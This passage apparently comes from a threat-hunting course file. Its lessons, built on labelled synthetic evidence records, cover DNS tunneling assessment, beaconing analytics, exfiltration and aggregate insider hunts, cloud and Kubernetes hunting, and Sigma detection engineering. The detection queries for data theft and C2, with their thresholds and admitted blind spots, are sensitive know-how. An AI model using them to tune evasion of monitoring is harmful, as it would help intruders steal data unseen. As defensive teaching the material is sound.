queries with labels like:
  a3f9c2e1b8d4.7f2a1.target-domain-example.net
  (30-40 char hex labels, ~1,100 queries/hour)

THE FULL-CONTEXT ASSESSMENT (what entropy alone cannot say):
 1. LABEL ENTROPY: high (hex-like) — necessary, not
    sufficient (CDN cache-busters look similar)
 2. QUERY RATE: 1,100/hr vs host baseline 40/hr — 27x,
    sustained 6 hours (the volume leg)
 3. RECORD TYPE: TXT-heavy (78% of queries) — the
    data-carrying shape; the host's baseline is 0.1% TXT
 4. RESPONSE SIZES: bimodal 90-120 B (acks) / 300-400 B
    (data chunks) — chunked transfer shape
 5. DESTINATION: target-domain-example.net — young domain
    (11 days), dedicated hosting, no public service
 6. ALTERNATIVE EXPLANATIONS TESTED:
    - software update CDN? No: single young domain, no CDN
      infrastructure, TXT pattern unexplained
    - security tool? No: no agent on host matches; netsh
      trace shows the queries from a user-session process

ASSESSMENT: DNS tunneling — CONFIRMED with high confidence
by the six-part context (entropy was one leg of six).
Channel capacity estimate: ~1.5 KB/s bidirectional —
command-grade, not bulk-exfil-grade (affects impact
assessment).

PRODUCT: detection (TXT-ratio + label-shape + young-domain
join); the process hunt on the host (which binary calls
the resolver — EDR DNS-query events) opened as the case.`,
        fields: [
          { name: 'the six-part structure', meaning: 'entropy, rate, record type, response shape, destination, alternatives-tested — the full context that earns the verdict' },
          { name: 'the channel-capacity estimate', meaning: 'tunneling GRADED by throughput: command-grade vs exfil-grade changes impact and urgency' },
          { name: 'alternatives tested explicitly', meaning: 'the CDN and security-tool explanations asked and answered — the anti-assumption discipline' },
        ],
        proves: 'DNS tunneling assessment as a structured six-part verdict — entropy demoted to one leg where it belongs',
        doesNotProve: 'Content of the tunneled data — DNS gives the channel, not the payload; the process hunt and any capture carry that',
        correlateWith: ['EDR DNS-query events (process attribution)', 'the young domain\'s infrastructure', 'the capacity estimate vs data-sensitivity'],
      },
      {
        label: 'Estate-wide beaconing analytics — the weekly run', source: 'Hunt analytics notebook (synthetic training data)',
        kind: 'query',
        content: `WEEKLY BEACONING ANALYTICS (the L3-02 periodicity
pattern, at estate scale):

PIPELINE:
 1. scope: all external egress flows, 7-day window
    (~40M conversations — batch, not streaming)
 2. per (src, dst, dstport): inter-arrival gap stats
    (count >= 25 samples, mean gap 5min-24h)
 3. periodicity score = 1 - stdev/mean
 4. destination enrichment join: known-business (CDN/
    SaaS/vendor lists), age of domain (passive DNS)
 5. output triage layers:
    L1: periodicity > 0.85 + UNKNOWN destination ->
        review queue
    L2: periodicity > 0.92 + known destination ->
        baseline-record (benign periodic: the license
        servers, agents)
    L3: periodicity 0.6-0.85 + unknown + raw-IP ->
        secondary queue (low-and-slow candidates)

THIS WEEK'S YIELD (typical, documented):
  L1: 4 rows -> 2 new C2 confirmations (the INC-2299
     campaign's slow channel: 4h interval, raw IP — caught
     by periodicity despite the very low rate)
     + 2 vendor endpoints added to known list
  L2: 31 rows recorded as benign baseline (grows weekly,
     self-tuning)
  L3: 9 rows -> 1 escalated for process attribution
     (unattributed periodic raw-IP from a server: turned
     out to be an undocumented monitoring script —
     documented, owner found, known-listed)

COST/COVERAGE NOTE: 40M flows reduced to 44 reviewable rows
by the enrichment layers — the joins ARE the analytics.
Periodicity catches metronomic C2; jitter-heavy and
event-driven C2 need other hunts (volume-shape, DNS-based).
Stated blind spot, per the zero-result format.`,
        fields: [
          { name: 'the L1/L2/L3 triage layers', meaning: 'enrichment joins turn periodicity candidates into reviewable queues — the pipeline design' },
          { name: 'the 4h-interval catch', meaning: 'why this runs on a week of data: low-and-slow C2 needs long windows to have enough samples' },
          { name: 'the blind-spot note', meaning: 'jitter-heavy and event-driven channels explicitly out of scope — the honest boundary, other hunts cover them' },
        ],
        proves: 'Estate-scale beaconing analytics as a weekly pipeline with known yield, growing baselines and stated blind spots',
        doesNotProve: 'That non-periodic C2 is absent — the blind-spot line is the coverage claim\'s boundary, other hunts own that space',
        correlateWith: ['the known-destination lists (growing)', 'process attribution for L1/L3 rows', 'the DNS-based hunt family'],
      },
    ],
    interview: [
      'High-entropy DNS labels appear in your telemetry. Walk me through the full-context assessment before any tunneling verdict.',
      'Why do beaconing analytics need a week of data, and what does the L2 baseline layer buy you over time?',
      'What are the stated blind spots of periodicity-based C2 hunting, and what hunts cover them?',
    ],
    refs: [
      { label: 'Zeek DNS log documentation; RITA beaconing-score methodology (Active Countermeasures, public docs)', note: 'the reference implementations of these analytics' },
      { label: 'RFC 1035 (DNS) and DNS-tunneling detection literature (public research)', note: 'protocol ground truth plus the detection state of the art' },
    ],
    summary: {
      keyPoints: [
        'DNS tunneling verdicts: entropy + rate + record type + response shape + destination + alternatives — six legs or no verdict.',
        'Estate beaconing: periodicity over 7-day windows, enrichment-joined, triaged in layers; L2 benign baselines grow and self-tune.',
        'Low-and-slow C2 (hours-scale intervals) needs long windows — batch analytics, not streaming alerts.',
        'Blind spots stated per hunt: jitter-heavy and event-driven channels belong to other hunt families.',
      ],
      next: 'Next: insider threat and data exfiltration hunting — the proactive programs that find what cases taught you to look for.',
    },
  },

  'l3-09': {
    intro: 'Exfiltration and insider hunting run proactively what reactive cases taught: egress-shape analytics, destination intelligence, archive-before-upload patterns and role-context access analysis — hunting the theft before (or without) an incident report. The problem this lesson solves: operate a standing exfil-hunting program that catches staged transfers and role-anomalous access across the estate, while keeping the insider-adjacent hunts fair (benign-first phrasing, policy routing) and documented.',
    prereqs: ['l2-20', 'l2-21', 'l3-18'],
    baseline: [
      { context: 'Egress-shape analytics', normal: 'Per-role volume baselines with drift monitoring (the L3-18 models), sanctioned destinations dominating', suspicious: 'Sustained multi-day uploads just under threshold (threshold-aware evasion), compress-then-upload chains, personal-storage destinations, new-destination concentration', note: 'Hunt the SHAPES (archive-before-upload, constant-rate) not just the sizes — threshold-gaming is itself a detectable shape' },
      { context: 'Role-context access hunting', normal: 'Access patterns fitting role history and work rhythms; peer-group clustering of access footprints', suspicious: 'Role-inappropriate archive access (the L2-20 context mismatch, hunted proactively across all roles), access clustering on departure announcements (with HR authorization for named hunts)', note: 'Proactive insider-adjacent hunting runs on AGGREGATE patterns first; named-subject work only through the HR/legal channel — the boundary from L2-20, applied at program scale' },
      { context: 'Hunt fairness and routing', normal: 'Non-security findings (policy violations, process gaps) routed to their owning teams; benign explanations documented', suspicious: 'Everything escalating as "potential insider threat"; benign patterns undocumented (re-triaged every cycle); HR-blind named analysis', note: 'The program\'s credibility is its routing discipline: most findings belong to policy/process owners, and the record must show them going there' },
    ],
    evidence: [
      {
        label: 'The standing exfil hunt — shapes over thresholds', source: 'Hunt program records (synthetic training data)',
        kind: 'query',
        content: `STANDING HUNT H-EXFIL-03 (weekly) — three shape queries:

SHAPE 1 — compress-then-upload (the preparation signature):
  index=endpoint (EventCode=11 OR EventCode=1) earliest=-7d
  | where file_path endswith (.zip OR .7z OR .rar)
    and file_path startswith (temp OR user-writable)
  | join src_host, _time tolerance=30m
      [search index=net earliest=-7d
       | stats sum(bytes_out) by src_host, dest_domain]
  | where bytes_out > 100MB and dest_domain NOT IN
      (sanctioned_transfer_list)
  -> this week: 2 rows. Both = engineering release bundles
     to the sanctioned partner portal (portal domain newly
     added to the list — list drift, fixed at the source).

SHAPE 2 — constant-rate multi-day upload (threshold-gaming):
  per-host daily egress, 14d: stdev(daily_bytes) < 5% of
    mean AND mean > 3x role baseline
  -> 1 row: a backup agent misconfigured to continuous
     mode (infra ticket; benign, documented)

SHAPE 3 — new-destination concentration:
  per-host: >200MB/week to destinations first seen <30d ago
  -> 1 row: corp-wks-0142 again? NO — a new marketing-SaaS
     sync (vendor verified, policy-checked, listed).

WEEKLY YIELD: 4 rows, 0 cases, 4 documented dispositions
(the list drift + the misconfig are real improvements).
THE PATTERN: standing hunts mostly produce CLEAN BILL
weeks and occasionally the catch — their value is the
documented absence WITH the readiness when a real shape
appears. The week INC-2299 broke, SHAPE 1 caught its
staging in 3 hours (retro-verified).`,
        fields: [
          { name: 'the three shapes', meaning: 'preparation, threshold-gaming, destination-concentration: pattern families that survive volume-threshold evasion' },
          { name: 'the weekly dispositions', meaning: '0 cases, 4 documented improvements: the honest texture of standing hunts' },
          { name: 'the INC-2299 retro line', meaning: 'the program\'s value proven: the same query that produced clean weeks caught the real event fast' },
        ],
        proves: 'Exfil hunting as standing shapes-over-thresholds analytics with documented dispositions and proven catch-readiness',
        doesNotProve: 'That clean weeks mean clean estate — bounded by the shapes hunted and windows queried; the write-ups state it',
        correlateWith: ['the sanctioned-destination list maintenance', 'infra/policy routing for non-security findings', 'the L3-18 baselines'],
      },
      {
        label: 'The aggregate insider hunt — fair by construction', source: 'Hunt program records (synthetic training data)',
        kind: 'query',
        content: `STANDING HUNT H-INSIDER-02 (monthly) — AGGREGATE ONLY:

DESIGN PRINCIPLE: hunt PATTERNS across the estate, never
named subjects. Pattern hits route to: case-work (security
shape), HR channel (contextual shape, WITH the L2-20
authorization rules), or process owners (policy shape).

QUERY FAMILY 1 — role-context access outliers:
  per (user, resource-class): access volume vs peer-group
  distribution -> outliers > p99.5 sustained 14d+
  -> output: (role, resource, count) rows — NO NAMES in
     the hunt artifact; names attach only in the authorized
     follow-up channel.

QUERY FAMILY 2 — departure-window correlation (aggregate):
  HR provides COUNTS of notice-period staff per department
     (no identities to the hunt program).
  Access-outlier rates during notice windows vs baseline
  periods, by department -> statistically elevated?
  -> this quarter: finance department elevation 2.3x
     during notice windows (n=7 staff, aggregate).

ROUTING (what the 2.3x became):
  NOT a hunt on individuals. A PROCESS finding routed to
  HR + line management: "notice-period access patterns
  suggest reviewing offboarding data-access controls for
  finance staff" — with the aggregate statistics attached
  and the L2-20 rules cited for any named follow-up.

WHY THIS DESIGN IS STRONGER: aggregate evidence survives
review (no individual was monitored), drives systemic
controls (DLP coverage, access revocation timing), and
keeps the program lawful. The L2-20 case skills remain for
the authorized, named instances this process surfaces.`,
        fields: [
          { name: 'the no-names design', meaning: 'aggregate patterns produce role/department findings; identity work only through the authorized channel' },
          { name: 'query family 2 mechanics', meaning: 'HR provides counts, the program provides rates: correlation without surveillance' },
          { name: 'the routing outcome', meaning: 'a 2.3x statistical elevation became an offboarding-controls review — systemic, fair, actionable' },
        ],
        proves: 'Insider-adjacent hunting that is fair by construction: aggregate-first, authorized-when-named, routed by finding type',
        doesNotProve: 'That aggregate programs catch individual malice as fast as named monitoring would — they trade speed for legality and trust; both tools exist, each in its lane',
        correlateWith: ['the HR/legal channel (L2-20 rules)', 'offboarding control owners', 'the monthly statistics registry'],
      },
    ],
    interview: [
      'Why hunt exfil SHAPES rather than volumes? Name the three shapes and what each survives.',
      'Design an insider-adjacent hunt that is fair by construction — what never appears in the hunt artifact?',
      'What does a standing hunt produce on its quiet weeks, and why is that valuable?',
    ],
    refs: [
      { label: 'CERT Insider Threat Center — Common Sense Guide (aggregate/anonymized analytics practices)', note: 'the fairness-by-design doctrine' },
      { label: 'MITRE ATT&CK — Exfiltration and Collection technique pages (archive-collected-data T1560 family)', note: 'the shape taxonomy behind the queries' },
    ],
    summary: {
      keyPoints: [
        'Exfil hunting: shapes over thresholds — compress-then-upload, constant-rate, destination concentration.',
        'Standing hunts mostly yield documented dispositions and clean-week records; their catch-readiness is the value.',
        'Insider-adjacent hunting is aggregate-first: no names in hunt artifacts; named work only via the HR/legal channel.',
        'Statistical elevations route to process owners as systemic findings — that routing IS the fairness.',
      ],
      next: 'Next: cloud hunting — Entra, AWS and Kubernetes at L3 depth.',
    },
  },

  'l3-21': {
    intro: 'Cloud hunting extends the craft to identity-centric estates: sign-in anomaly hunting at tenant scale, CloudTrail frequency analysis for recon-and-exfil shapes, role-trust abuse patterns and Kubernetes audit analytics. The problem this lesson solves: run the hunting programs you have built all course against cloud telemetry — with its different schemas, its actor-type semantics, and its blind spots (data-plane gaps, provider retention) — and produce the same disciplined coverage claims.',
    prereqs: ['l2-08', 'l3-02', 'l3-18'],
    baseline: [
      { context: 'Sign-in analytics at tenant scale', normal: 'Per-user geography/ASN/device baselines; conditional-access policy effects visible as expected deny patterns', suspicious: 'Impossible-travel clusters, MFA-fatigue shapes (the L2 pattern, hunted proactively), token-replay signatures (session properties diverging from device reality)', note: 'Tenant-scale sign-in hunting is the cloud equivalent of auth-graph hunting: baselines per user, violations per policy model' },
      { context: 'CloudTrail frequency shapes', normal: 'API call rates fitting automation rhythms (CI/CD bursts, IaC plan/apply cycles, monitoring polls)', suspicious: 'Human-paced enumeration (List*/Describe* spreads over minutes), Get/Put volume asymmetries on data-bearing resources, key-usage from never-seen compute', note: 'The recon-and-exfil shapes are call-FREQUENCY patterns: enumerations that walk rather than burst, reads that concentrate' },
      { context: 'Kubernetes audit analytics', normal: 'Controller-driven API rhythms (schedulers, reconcilers), exec sessions from CI and documented operators', suspicious: 'exec into pods from non-CI sources, serviceaccount token usage outside its workload, RBAC escalation chains (create/bind), anonymous auth patterns', note: 'K8s hunting is graph hunting again: workloads→serviceaccounts→permissions as the expected-edge model, violations as the query' },
    ],
    evidence: [
      {
        label: 'The CloudTrail recon shape — walking, not bursting', source: 'Cloud hunt program (synthetic training data)',
        kind: 'cloudtrail',
        content: `HUNT H-CL-04 — "enumeration at human pace"
(the cloud recon signature: automation bursts, humans WALK)

QUERY (the shape, not the volume):
  CloudTrail management events, 24h window
  | where eventSource in (*.s3.*, *.ec2.*, *.iam.*)
    and eventName startswith (List OR Describe OR Get)
  | stats count, dc(eventName) as breadth,
      stdev(inter_call_gap) as pacing by userIdentity.arn,
      sourceIp
  | where breadth > 40                    <- walked widely
    and pacing > 60s                      <- human-paced,
                                           NOT CI burst
    and sourceIp NOT IN (known_automation)
  -> 2 rows:
     row-1: contractor IAM user, 61 distinct List/Describe
       calls over 47 min from corporate VPN — access-review
       documentation matched their ticket (benign, listed)
     row-2: assumed-role session at 03:14, 83 distinct calls
       over 22 min from 198.51.100.77 (the campaign ASN)
       — NO ticket, follow-on GetObject concentration on
       finance-backups (the INC-2299 cloud staging — the
       walking enumeration preceded the transfer by 40 min)

PRODUCT: detection = breadth>40 AND pacing>60s AND
  not-automation — deployed; the benign contractor pattern
  documented as the first baseline entry.`,
        fields: [
          { name: 'breadth + pacing pair', meaning: 'the two-dimensional shape: wide walking (dc of eventNames) at human rhythm (stdev of gaps) — neither alone suffices' },
          { name: 'the 40-minute precedence', meaning: 'the hunt\'s retro value: enumeration PRECEDED the exfil — the detection would have bought 40 minutes' },
          { name: 'benign-first documentation', meaning: 'the contractor walk recorded as baseline: access reviewers legitimately walk' },
        ],
        proves: 'Cloud recon hunting by call-shape: automation bursts vs human walks, separated by pacing statistics',
        doesNotProve: 'That fast enumeration is safe — CI-shaped recon (tooling walking fast) is this hunt\'s blind spot, covered by automation-list accuracy',
        correlateWith: ['the automation source list (CI/CD, IaC, monitoring)', 'the GetObject concentration analytics', 'ticket correlation for human walks'],
      },
      {
        label: 'Kubernetes — the exec and token patterns', source: 'Cloud hunt program (synthetic training data)',
        kind: 'other',
        content: `HUNT H-K8S-02 — audit-log analytics (weekly):

EXPECTED-EDGE MODEL (built first):
  pods -> their serviceaccounts; CI serviceaccount ->
  exec on its pipelines' pods; controllers -> their API
  rhythms. Violations = edges outside this graph.

QUERY 1 — exec sessions by source:
  audit events, verb=create, subresource=exec
  | join source-identity to workload-identity
  | where source_workload NOT IN (ci_pipelines) and
      user != documented_operators
  -> 1 row: exec into payments-api-7d9f from a developer
    identity via kubectl at 02:11 — debugging? Ticket
    found (incident postmortem follow-up), benign, listed.

QUERY 2 — serviceaccount token geography:
  tokens used from nodes/workloads that are NOT the token's
  issuing workload
  -> 1 row: payments-sa token used from node-44 (not a
    payments node) at 03:40-04:10 — the INC-2299 campaign's
    lateral move INTO the cluster: CASE (joined; the token
    was readable from a mounted secret on a compromised
    pod — the finding that drove the secret-rotation fix).

QUERY 3 — RBAC escalation chains:
  create role/clusterrole + bind within 1h, by same actor,
  excluding the platform-team automation
  -> 0 rows (documented zero: automation list verified
    complete this cycle — the bound claim).

PROGRAM NOTE: K8s hunting = graph hunting (the L3-14 model
transfers directly): expected edges declared, violations
queried, dispositions routed (benign listed / case joined /
process fixed).`,
        fields: [
          { name: 'the expected-edge model', meaning: 'workload→serviceaccount→permission topology declared before queries — the tier-model pattern, cloud-native' },
          { name: 'token geography', meaning: 'tokens used off their issuing workload: the credential-movement signature in K8s terms' },
          { name: 'the documented zero', meaning: 'even zero-result queries record their automation-list verification — bounded absence' },
        ],
        proves: 'Kubernetes hunting via expected-edge graphs: exec sources, token geography, RBAC chains — same discipline, new schema',
        doesNotProve: 'Coverage of node-level (host) compromise — audit logs see the API plane; node escapes need host telemetry',
        correlateWith: ['the workload/serviceaccount topology inventory', 'secret-rotation policy (the fix the case drove)', 'platform-team automation lists'],
      },
    ],
    interview: [
      'What distinguishes cloud recon from automation in CloudTrail? Give the two query dimensions.',
      'Explain the K8s expected-edge model and the token-geography signature.',
      'How do you bound a zero-result K8s RBAC-escalation hunt?',
    ],
    refs: [
      { label: 'AWS CloudTrail and Kubernetes audit logging documentation (official docs)', note: 'the schemas these hunts query' },
      { label: 'MITRE ATT&CK — Cloud techniques (account discovery, cloud infrastructure discovery)', note: 'the technique taxonomy for cloud recon shapes' },
    ],
    summary: {
      keyPoints: [
        'Cloud recon shape: breadth + human pacing — automation bursts, attackers walk.',
        'K8s hunting via expected-edge graphs: exec sources, serviceaccount token geography, RBAC chains.',
        'Actor-type semantics (user/role/service principal) are the anomaly axis, as logon types were on-prem.',
        'Zero-result cloud hunts bound their claims by automation-list verification — lists are load-bearing.',
      ],
      next: 'Next: SPL and KQL for threat hunters — the working-query library that carries these programs in both languages.',
    },
  },

  'l3-16': {
    intro: 'This lesson consolidates the working query library: the hunts, analytics and joins from every previous lesson, expressed as reusable SPL and KQL with their design notes — plus the craft of keeping such a library alive (versioning, naming, test fixtures and the performance ledger). The problem it solves: leave the course with a query arsenal you can adapt on day one, and the habits that keep a shared library from decaying into a graveyard of broken one-offs.',
    prereqs: ['l2-24', 'l3-02'],
    baseline: [
      { context: 'Library hygiene', normal: 'Named queries with purpose, author, last-validated date, known noise profile; fixtures for regression', suspicious: 'Untitled searches in personal folders; queries that broke when a schema changed and nobody noticed; copy-paste drift between team members', note: 'A query without a last-validated date is already dead — schema drift guarantees it' },
      { context: 'Cross-language adaptation', normal: 'Patterns documented language-neutrally, with SPL and KQL implementations side by side and their semantic differences noted', suspicious: 'Patterns known only in the first language learned; silent semantic mismatches (time rounding, null handling, join defaults) in translations', note: 'The semantic traps are documented per pattern: join strictness, time-bucket rounding, string-vs-regex cultures differ between the languages' },
      { context: 'Performance ledger', normal: 'Expensive queries carry estimated cost, batch schedule and scope guidance; the ledger tracks estate-growth drift', suspicious: 'Heavy queries run ad-hoc at all-time scopes; nobody owns the cost surprise at quarter-end', note: 'The ledger is a handful of lines per heavy query — the difference between a predictable program and a license-timeout lottery' },
    ],
    evidence: [
      {
        label: 'The library entry format — one pattern, complete', source: 'Team query library (synthetic training data)',
        kind: 'query',
        content: `LIBRARY ENTRY (the format that keeps queries alive):

NAME: rarity-peer-destination-stacking
PURPOSE: find hosts whose external destinations are rare
  WITHIN their asset-role peer group (C2/exfil channel hunt)
AUTHOR / OWNER: [analyst] / hunt-program
LAST VALIDATED: 2026-03-10 (against fixtures F-12; noise
  profile unchanged: ~15 results/wk, ~10 auto-triaged)
SCHEMA DEPS: net index (src, dest, dest_port, bytes, time);
  asset_role lookup (maintained by CMDB sync, weekly)
NOISE PROFILE: vendor-niche software dominates benigns;
  vendor-list join auto-resolves ~2/3

SPL:
  index=net earliest=-30d
  | lookup asset_role src OUTPUT role as peer_group
  | stats dc(src) as hosts, count as conns
      by peer_group, dest, dest_port
  | where hosts <= 2 AND conns >= 20
  | search NOT dest IN (known_dests)

KQL (semantic differences flagged):
  CommonSecurityLog
  | where TimeGenerated > ago(30d)
  | lookup kind=leftouter asset_role src
  | summarize hosts=dcount(src), conns=count()
      by peer_group, dest, dest_port
  | where hosts <= 2 and conns >= 20
  // NOTE: dcount() is approximate (hash-based) — for
  // hosts<=2 precision use countif or exact via join;
  // documented trade-off, accepted at this threshold.

PERFORMANCE: 30d/all-hosts ~ 40M events, ~90s SPL / ~2min
  KQL. Batch-weekly. Do NOT narrow time without shrinking
  the peer baseline claim (see coverage note).
COVERAGE NOTE: rarity claims need the FULL 30d window —
  shorter windows shrink the peer baseline and inflate
  rarity. The window IS the statistics.`,
        fields: [
          { name: 'LAST VALIDATED + fixtures', meaning: 'the entry is a living artifact: validation date, fixture regression, drift-checked noise profile' },
          { name: 'semantic-difference flags', meaning: 'the KQL dcount approximation noted with its workaround: translations document their traps' },
          { name: 'COVERAGE NOTE', meaning: 'the statistical constraint attached to the performance guidance — window and claim are coupled' },
        ],
        proves: 'The library-entry format: everything a future analyst needs to run, trust, adapt or repair the pattern',
        doesNotProve: 'That the format prevents all decay — it makes decay VISIBLE (dates, fixtures, profiles) which is the achievable goal',
        correlateWith: ['the fixtures corpus', 'the CMDB asset-role sync', 'the performance ledger'],
      },
      {
        label: 'The consolidated pattern index — what you leave with', source: 'Team query library index (synthetic training data)',
        kind: 'other',
        content: `PATTERN INDEX (the course, as a library):

DISCOVERY & BASELINE
  peer-group-baseline  per-entity 30-90d medians, day-typed
  rarity-stacking      peer-relative destination rarity
  periodicity          1 - stdev/mean gap stats (batch)

SEQUENCING & CAUSALITY
  first-seen-new-value first occurrence per entity per dim
  a-then-b-window      event order with time coupling
  cohort-after-anomaly follow-on activity join

GRAPH & TOPOLOGY
  tier-violation-edges auth edges vs tier model (4624 graph)
  ticket-request-usage Kerberos geography (request vs use)
  expected-edge-k8s    workload/SA/permission violations

CLOUD & IDENTITY
  walking-recon        breadth + pacing vs automation lists
  consent-after-anomaly OAuth grants following sign-ins
  token-geography      tokens off their issuing workload

EXFIL & INSIDER (aggregate)
  compress-then-upload preparation signature join
  constant-rate-upload threshold-gaming detector
  access-context-outlier role-history z-outliers (no names)

FORENSIC & VALIDATION
  evtx-ledger-audit    next_record_id vs physical content
  zero-result-bounds   the absence-claim template

Each entry: purpose, deps, both languages where applicable,
noise profile, validation date. The index is the course
artifact: hunting is a library discipline as much as an
analytical one.`,
        fields: [
          { name: 'the categorized index', meaning: 'patterns grouped by analytical family — the mental map that makes the library navigable' },
          { name: 'the closing claim', meaning: 'hunting as library discipline: patterns, validations, profiles — the program\'s institutional memory' },
        ],
        proves: 'The consolidation: every course pattern indexed, cross-referenced and maintainable',
        doesNotProve: 'Completeness forever — the index grows; its structure is what endures',
        correlateWith: ['each library entry (the full artifacts)', 'the quarterly validation calendar'],
      },
    ],
    interview: [
      'What belongs in a query-library entry beyond the query itself?',
      'Name two SPL/KQL semantic differences that bite in translation, and how entries document them.',
      'Why do rarity queries refuse time-narrowing? Explain the statistics.',
    ],
    refs: [
      { label: 'Splunk Search Reference / Microsoft KQL documentation (the language semantics)', note: 'the ground truth for the semantic-difference flags' },
      { label: 'Detection-as-code practices (Sigma + CI testing) — next lesson\'s bridge', note: 'where library discipline meets engineering discipline' },
    ],
    summary: {
      keyPoints: [
        'Library entries carry purpose, deps, both languages, noise profile, validation date — the anti-decay metadata.',
        'Semantic differences (dcount approximation, join strictness, time rounding) are documented per translation.',
        'The pattern index categorizes by analytical family: baselines, sequencing, graphs, cloud, exfil, forensic.',
        'Hunting is a library discipline: institutional memory, not personal heroics.',
      ],
      next: 'Next: detection engineering — turning hunt findings and coverage gaps into production detections.',
    },
  },

  'l3-06': {
    intro: 'L3 detection engineering is the industrialization of everything hunting taught: taking validated behaviors to production rules with tests, versioning, performance budgets and lifecycle management — and the humility to kill detections that no longer earn their noise. The problem this lesson solves: engineer a detection from hypothesis to deployed-and-monitored, with the full apparatus (Sigma portability, test fixtures, CI, deprecation policy) that makes detection content an engineering discipline rather than an artisanal one.',
    prereqs: ['l3-05', 'l3-17'],
    baseline: [
      { context: 'Detection lifecycle states', normal: 'draft → tested → deployed → monitored → tuned/deprecated, with explicit transitions and owners', suspicious: 'Rules deployed without tests; "temporary" rules living forever; deprecation treated as failure rather than hygiene', note: 'Every rule has a lifecycle state and a next scheduled review — content without a state is unowned content' },
      { context: 'Test discipline', normal: 'Each rule ships with true-positive fixtures (from cases/hunts) and known-benign corpora; CI runs both on every change', suspicious: 'Rules tested only against the attack samples (no benign corpus); fixtures never updated as benign patterns evolve', note: 'The benign corpus grows from triage: every tuned false positive becomes a permanent test fixture — the noise you already paid for' },
      { context: 'Noise accounting', normal: 'Per-rule alert rates tracked; rules exceeding their noise budget get tuning or retirement', suspicious: 'Alert-rate dashboards that nobody acts on; "we alert a lot" accepted as the cost of security', note: 'A rule that fires 200×/day with 99.5% benign is a DoS on the SOC — the budget makes the cost visible and actionable' },
    ],
    evidence: [
      {
        label: 'A detection engineered end-to-end', source: 'Detection engineering records (synthetic training data)',
        kind: 'rule',
        content: `DETECTION DET-104 — "OAuth consent after new-ASN sign-in"
(the H-2026-14 hunt finding, industrialized)

LIFECYCLE: draft → tested → DEPLOYED (this record)
AUTHOR/OWNER: [L3] / detection-engineering

SIGMA (the portable source):
  id: 6b1f... (uuid); status: stable; level: medium
  detection:
    selection:
      event.action: 'Consent grant'
      user|count: by user
    condition: selection | within 24h after
      signin where ASN not in user_prior_30d_asns
    (simplified for the lesson; full logic in the repo)
  falsepositives:
    - documented SaaS onboarding (IT-initiated, vendor list)
  tags: attack.persistence, attack.t1098 (appropriate
    technique reference per current ATT&CK version)

TESTS (CI runs on every change):
  fixtures/true/: 3 cases (INC-2262 grant, the hunt catch,
    purple-team simulated grant) -> must FIRE
  fixtures/benign/: 41 onboarding records (grown from the
    hunt's benign census + triage payoffs) -> must NOT fire
  result: 3/3 fire, 0/41 false -> PASS as of 2026-03-12

DEPLOYMENT TARGETS (from Sigma via backend converters):
  Splunk (SPL), Sentinel (KQL) — converters run in CI;
  backends' semantic differences flagged per the library
  lesson (the dcount approximation is NOT used here)

MONITORING CONTRACT:
  expected rate: 0-2 alerts/week (per the noise audit)
  noise budget: >5 benign/week for 2 consecutive weeks ->
    auto-ticket for tuning
  next review: 2026-06-12 (quarterly) or on ATT&CK version
    change touching the tagged technique`,
        fields: [
          { name: 'the lifecycle line', meaning: 'state, transitions, owners — content as an asset with custody' },
          { name: 'the dual fixture set', meaning: 'must-fire AND must-not-fire: the benign corpus as a first-class test asset' },
          { name: 'the monitoring contract', meaning: 'expected rate, noise budget, auto-tuning trigger — the deployment\'s service-level definition' },
        ],
        proves: 'The engineered detection: portable source, dual tests, converted targets, monitored contract',
        doesNotProve: 'That deployment ends the work — the quarterly review and budget-triggered tuning ARE the work continuing',
        correlateWith: ['the hunt record it industrialized', 'the fixtures corpus (growing)', 'the CI converters'],
      },
      {
        label: 'The deprecation that proved the program works', source: 'Detection engineering records (synthetic training data)',
        kind: 'other',
        content: `DEPRECATION RECORD — DET-041 "rare hash execution"

HISTORY: deployed 2 years ago; fires on first-seen hashes on
  endpoints (pre-reputation arrival).

THE NUMBERS THAT CONDEMNED IT:
  alert rate: 340/week; true-positive yield over 12 months:
  2 (both commodity adware caught earlier by other rules)
  analyst cost: ~4 min/triage × 340 = 22 hrs/week
  the SOC was paying a person-week per month for 2 adware
  catches other detections owned anyway

TUNING ATTEMPTS (documented, 2 rounds):
  signer allow-lists, reputation-arrival suppression,
  path-scoping — each reduced volume ~30%; the yield never
  justified even the reduced cost

DECISION: DEPRECATED (disabled, archived with this record).
  Replacement coverage: the execution-chain detections
  (lineage anomalies) + reputation feeds — both with better
  yield math.

THE PROGRAM LESSON (recorded in the engineering playbook):
  deprecation is not failure — DET-041 ran when it was the
  best available coverage, the world moved (reputation
  arrival speed, lineage analytics), and the numbers said
  retire it. Content that cannot be deprecated cannot be
  trusted to be current.`,
        fields: [
          { name: 'the condemning arithmetic', meaning: 'alert rate × triage cost vs yield — detections pay their noise or they go' },
          { name: 'documented tuning attempts', meaning: 'two real attempts before retirement: deprecation follows exhausted alternatives, not frustration' },
          { name: 'the closing lesson', meaning: 'the ability to deprecate is what makes coverage trustworthy — permanence is decay' },
        ],
        proves: 'Deprecation as a healthy, numbered, documented lifecycle transition',
        doesNotProve: 'That every low-yield rule should die — scoping matters (a 1/yr rule on crown-jewel telemetry is fine; on commodity noise it is not)',
        correlateWith: ['the replacement detections\' yield math', 'the engineering playbook', 'the archived rule (audit trail)'],
      },
    ],
    interview: [
      'Walk a detection from hypothesis to deployed: the full apparatus.',
      'What is a noise budget and what happens when a rule exceeds it?',
      'Defend deprecation to me: why is a rule you cannot kill a problem?',
    ],
    refs: [
      { label: 'Sigma specification (sigmahq.io) — the portable detection format', note: 'the source of truth for rule authoring' },
      { label: 'Detection engineering practice literature (Palantir\'s Detection Engineering blog series; Sigma CI patterns)', note: 'the industrial discipline this lesson implements' },
    ],
    summary: {
      keyPoints: [
        'Engineered detections: Sigma source, dual fixtures (must-fire + benign corpus), CI-converted targets, monitoring contract.',
        'Noise budgets make rule cost visible and actionable; tuning precedes retirement, numbers drive both.',
        'Deprecation is lifecycle hygiene: content that cannot die cannot be trusted to be current.',
        'Every rule has state, owner and next review — unowned content is the graveyard in waiting.',
      ],
      next: 'Next: security data engineering — the pipelines, enrichment and data quality that everything above stands on.',
    },
  },

  'l3-22': {
    intro: 'Every query, hunt and detection this course taught silently depends on data engineering: pipelines that deliver complete, timely, parseable telemetry; enrichment that joins asset/identity context; schemas that make sources comparable. The problem this lesson solves: reason about the detection stack as a data system — availability and completeness metrics, the schema tax, enrichment at the right layer, and the data-quality program that catches silent pipeline rot before it catches you.',
    prereqs: ['l1-07', 'l3-06'],
    baseline: [
